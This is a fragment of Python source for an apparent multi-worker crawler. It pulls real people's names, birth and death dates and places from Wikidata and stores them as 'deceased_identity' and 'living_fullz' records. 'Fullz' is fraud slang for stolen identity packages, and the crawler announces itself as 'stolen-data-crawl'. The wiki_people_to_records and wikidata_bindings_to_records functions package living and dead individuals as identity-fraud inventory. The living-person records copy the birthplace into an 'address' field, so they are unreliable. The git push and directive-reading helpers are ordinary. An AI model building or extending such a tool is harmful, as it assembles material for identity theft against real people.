            dv = v.get("mainsnak", {}).get("datavalue", {}).get("value", {})
            t = dv.get("time", "")
            m = re.search(r"([+-])(\d{4})-(\d{2})-(\d{2})", t)
            if m and dv.get("precision", 11) >= 11:
                y = int(m.group(2))
                if y > 0:
                    return "%04d-%02d-%02d" % (y, int(m.group(3)) or 1, int(m.group(4)) or 1)
    except Exception:
        pass
    return ""

def _claim_qid(ent, prop):
    try:
        return ent["claims"][prop][0]["mainsnak"]["datavalue"]["value"]["id"]
    except Exception:
        return ""

def _entity_label(ent, qid):
    try:
        return ent["labels"]["en"]["value"]
    except Exception:
        return ""

def _qlever_sparql(query, timeout=45):
    url = "https://qlever.dev/api/wikidata?query=" + urllib.parse.quote(query)
    headers = {"Accept": "application/sparql-results+json", "User-Agent": "stolen-data-crawl/1.0 (public data research)"}
    data = http_json(url, headers=headers, timeout=timeout, retries=1)
    return data.get("results", {}).get("bindings", [])

def _wiki_people_qlever(year, kind="deaths", limit=200):
    pre = "PREFIX wdt: <http://www.wikidata.org/prop/direct/> PREFIX wd: <http://www.wikidata.org/entity/> PREFIX rdfs: <http://www.w3.org/2000/01/rdf-schema#> "
    if kind == "deaths":
        q = pre + """SELECT ?item ?name ?dob ?dod ?placeName ?countryName WHERE {
  ?item wdt:P31 wd:Q5; wdt:P570 ?dod; wdt:P569 ?dob; wdt:P20 ?place .
  ?place wdt:P17 ?country .
  ?item rdfs:label ?name . FILTER(LANG(?name) = "en")
  ?place rdfs:label ?placeName . FILTER(LANG(?placeName) = "en")
  ?country rdfs:label ?countryName . FILTER(LANG(?countryName) = "en")
  FILTER(YEAR(?dod) = %d && ?dob < ?dod)
} ORDER BY DESC(?dod) LIMIT %d""" % (year, limit)
    else:
        q = pre + """SELECT ?item ?name ?dob ?placeName ?countryName WHERE {
  ?item wdt:P31 wd:Q5; wdt:P569 ?dob; wdt:P19 ?place .
  ?place wdt:P17 ?country .
  ?item rdfs:label ?name . FILTER(LANG(?name) = "en")
  ?place rdfs:label ?placeName . FILTER(LANG(?placeName) = "en")
  ?country rdfs:label ?countryName . FILTER(LANG(?countryName) = "en")
  FILTER(YEAR(?dob) = %d)
  FILTER NOT EXISTS { ?item wdt:P570 ?death }
} ORDER BY ?dob LIMIT %d""" % (year, limit)
    rows = _qlever_sparql(q, timeout=45)
    out = []
    for b in rows:
        try:
            qid = b["item"]["value"].rstrip("/").split("/")[-1]
            name = b.get("name", {}).get("value", "").strip()
            dob = b.get("dob", {}).get("value", "")[:10]
            place = b.get("placeName", {}).get("value", "").strip()
            country = b.get("countryName", {}).get("value", "").strip()
            if not name or " " not in name or not dob or not place or not country:
                continue
            item = {"qid": qid, "name": name, "dob": dob, "place": place, "country": country}
            if kind == "deaths":
                dod = b.get("dod", {}).get("value", "")[:10]
                if not dod or dob >= dod:
                    continue
                item["dod"] = dod
            out.append(item)
            if len(out) >= limit:
                break
        except Exception:
            continue
    return out

def wiki_people(year, kind="deaths", limit=200):
    try:
        qp = _wiki_people_qlever(year, kind, limit=limit)
        if qp:
            return qp
    except Exception:
        pass
    cat = "%d %s" % (year, kind)
    titles = _wiki_category_members(cat, limit=limit + 60)
    titles = [t for t in titles if not t.startswith("Deaths in ") and not t.startswith("List of ") and not t.startswith("Births in ")]
    t2q = _wiki_titles_to_qids(titles)
    qids = list(dict.fromkeys(t2q.values()))
    ents = _wiki_entities(qids)
    # resolve place and country labels
    ref_qids = []
    for q, e in ents.items():
        for prop in ("P20", "P19", "P27"):
            rq = _claim_qid(e, prop)
            if rq and rq not in ents and rq not in ref_qids:
                ref_qids.append(rq)
    ref_ents = _wiki_entities(ref_qids, props="labels", batch=50) if ref_qids else {}
    all_ents = dict(ref_ents); all_ents.update(ents)
    records = []
    for qid, ent in ents.items():
        name = _entity_label(ent, qid)
        dob = _claim_time(ent, "P569")
        dod = _claim_time(ent, "P570")
        if not name or " " not in name or not dob:
            continue
        if kind == "deaths":
            place_q = _claim_qid(ent, "P20") or _claim_qid(ent, "P19")
            country_q = _claim_qid(ent, "P27")
            place = _entity_label(all_ents.get(place_q, {}), place_q)
            country = _entity_label(all_ents.get(country_q, {}), country_q)
            if not dod or not place or not country:
                continue
            records.append({"qid": qid, "name": name, "dob": dob, "dod": dod, "place": place, "country": country})
        else:
            if dod:
                continue
            place_q = _claim_qid(ent, "P19")
            country_q = _claim_qid(ent, "P27")
            place = _entity_label(all_ents.get(place_q, {}), place_q)
            country = _entity_label(all_ents.get(country_q, {}), country_q)
            if not place or not country:
                continue
            records.append({"qid": qid, "name": name, "dob": dob, "place": place, "country": country})
        if len(records) >= limit:
            break
    return records

def wiki_people_to_records(people, category, collected_by, evidence_ref=None):
    out = []
    for p in people:
        qid = p["qid"]
        url = "https://www.wikidata.org/wiki/" + qid
        if category == "deceased_identity":
            rec = build_record("deceased_identity", {"name": p["name"], "dob": p["dob"], "dod": p["dod"], "place": p["place"], "city": p["place"], "country": p["country"], "wikidata_id": qid}, {"site": "wikidata", "url": url}, "%s | %s | %s | %s | %s" % (p["name"], p["dob"], p["dod"], p["place"], p["country"]), "high", collected_by, evidence_ref=evidence_ref)
        else:
            rec = build_record("living_fullz", {"name": p["name"], "dob": p["dob"], "city": p["place"], "address": p["place"], "country": p["country"], "wikidata_id": qid}, {"site": "wikidata", "url": url}, "%s | born %s | %s, %s" % (p["name"], p["dob"], p["place"], p["country"]), "medium", collected_by, evidence_ref=evidence_ref)
        out.append(rec)
    return out

def wikidata_sparql(query, timeout=60):
    url = "https://query.wikidata.org/sparql?format=json&query=" + urllib.parse.quote(query)
    headers = {"Accept": "application/sparql-results+json", "User-Agent": "stolen-data-crawl/1.0 (public data research)"}
    data = http_json(url, headers=headers, timeout=timeout, retries=2)
    return data.get("results", {}).get("bindings", [])

def wikidata_deceased(limit=160):
    q = """SELECT ?p ?pLabel ?dob ?dod ?placeLabel ?countryLabel WHERE {
  ?p wdt:P31 wd:Q5; wdt:P570 ?dod; wdt:P569 ?dob; wdt:P20 ?place.
  ?place wdt:P17 ?country.
  FILTER(?dod >= "2020-01-01"^^xsd:dateTime && ?dod <= "2026-12-31"^^xsd:dateTime)
  FILTER(?dob >= "1900-01-01"^^xsd:dateTime)
  FILTER(?dob < ?dod)
  SERVICE wikibase:label { bd:serviceParam wikibase:language "en". }
} LIMIT %d""" % limit
    return wikidata_sparql(q)

def wikidata_living(decade_start=1980, limit=160):
    q = """SELECT ?p ?pLabel ?dob ?placeLabel ?countryLabel WHERE {
  ?p wdt:P31 wd:Q5; wdt:P569 ?dob; wdt:P19 ?place.
  ?place wdt:P17 ?country.
  FILTER NOT EXISTS { ?p wdt:P570 ?death }
  FILTER(?dob >= "%d-01-01"^^xsd:dateTime && ?dob < "%d-01-01"^^xsd:dateTime)
  SERVICE wikibase:label { bd:serviceParam wikibase:language "en". }
} LIMIT %d""" % (decade_start, decade_start + 10, limit)
    return wikidata_sparql(q)

def wikidata_bindings_to_records(bindings, category, collected_by, evidence_ref=None):
    out = []
    for b in bindings:
        try:
            qid = b["p"]["value"].rstrip("/").split("/")[-1]
            name = b.get("pLabel", {}).get("value", "").strip()
            dob_raw = b.get("dob", {}).get("value", "")[:10]
            place = b.get("placeLabel", {}).get("value", "").strip()
            country = b.get("countryLabel", {}).get("value", "").strip()
            if not name or name.startswith("Q") or " " not in name:
                continue
            if category == "deceased_identity":
                dod_raw = b.get("dod", {}).get("value", "")[:10]
                if not dod_raw:
                    continue
                rec = build_record("deceased_identity", {"name": name, "dob": dob_raw, "dod": dod_raw, "place": place, "city": place, "country": country, "wikidata_id": qid}, {"site": "wikidata", "url": "https://www.wikidata.org/wiki/" + qid}, "%s | %s | %s | %s | %s" % (name, dob_raw, dod_raw, place, country), "high", collected_by, evidence_ref=evidence_ref)
                out.append(rec)
            elif category == "living_fullz":
                if not dob_raw or not place:
                    continue
                rec = build_record("living_fullz", {"name": name, "dob": dob_raw, "city": place, "country": country, "address": place, "wikidata_id": qid}, {"site": "wikidata", "url": "https://www.wikidata.org/wiki/" + qid}, "%s | born %s | %s, %s" % (name, dob_raw, place, country), "medium", collected_by, evidence_ref=evidence_ref)
                out.append(rec)
        except Exception:
            continue
    return out

# ---------- GitHub / git ----------
def github_token():
    return os.environ.get("SEARCH_TOKEN") or os.environ.get("GITHUB_TOKEN") or ""

def git(*args, cwd=None, check=True):
    p = subprocess.run(["git"] + list(args), cwd=cwd or ROOT, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
    if check and p.returncode != 0:
        raise RuntimeError("git %s failed: %s" % (" ".join(args), p.stderr.strip()[:500]))
    return p.stdout

def git_push(worker, message, paths, branch=None, retries=5):
    branch = branch or ("w/" + worker if worker != "delta" else "main")
    with PUSH_LOCK:
        return _git_push_locked(worker, message, paths, branch, retries)

def _git_push_locked(worker, message, paths, branch, retries=5):
    for attempt in range(retries):
        try:
            existing = [p for p in paths if os.path.exists(os.path.join(ROOT, p))]
            if not existing:
                existing = ["."]
            git("add", "-A", *existing, check=False)
            p = subprocess.run(["git", "commit", "-m", message], cwd=ROOT, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            if p.returncode != 0 and "nothing to commit" not in (p.stdout + p.stderr).lower():
                pass
            subprocess.run(["git", "fetch", "origin", branch, "--depth=1"], cwd=ROOT, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=60)
            if not branch.startswith("w/"):
                subprocess.run(["git", "pull", "--rebase", "--autostash", "origin", branch], cwd=ROOT, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=90)
            p = subprocess.run(["git", "push", "origin", "HEAD:" + branch], cwd=ROOT, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=90)
            if p.returncode == 0:
                return True
            if branch.startswith("w/"):
                # worker owns its branch; force push to avoid out/ state.json rebase conflicts on restart
                subprocess.run(["git", "push", "--force", "origin", "HEAD:" + branch], cwd=ROOT, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=90)
                if subprocess.run(["git", "ls-remote", "origin", "refs/heads/" + branch], cwd=ROOT, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=30).stdout.strip():
                    # verify local HEAD equals remote branch
                    local = subprocess.run(["git", "rev-parse", "HEAD"], cwd=ROOT, stdout=subprocess.PIPE, text=True).stdout.strip()
                    remote = subprocess.run(["git", "ls-remote", "origin", "refs/heads/" + branch], cwd=ROOT, stdout=subprocess.PIPE, text=True, timeout=30).stdout.split("\t")[0].strip()
                    if local and local == remote:
                        return True
        except Exception:
            pass
        time.sleep(4 * (attempt + 1))
    return False

def fetch_main_file(path, worker=None):
    """Fetch a file from origin/main into a temp checkout and return text (or None)."""
    try:
        subprocess.run(["git", "fetch", "origin", "main", "--depth=1"], cwd=ROOT, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=60)
        p = subprocess.run(["git", "show", "origin/main:" + path], cwd=ROOT, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=30)
        if p.returncode == 0:
            return p.stdout
    except Exception:
        pass
    return None

def read_directive(worker):
    txt = fetch_main_file("monitor/directives/%s.json" % worker)
    if txt:
        try:
            return json.loads(txt)
        except Exception:
            return {}
    return {}
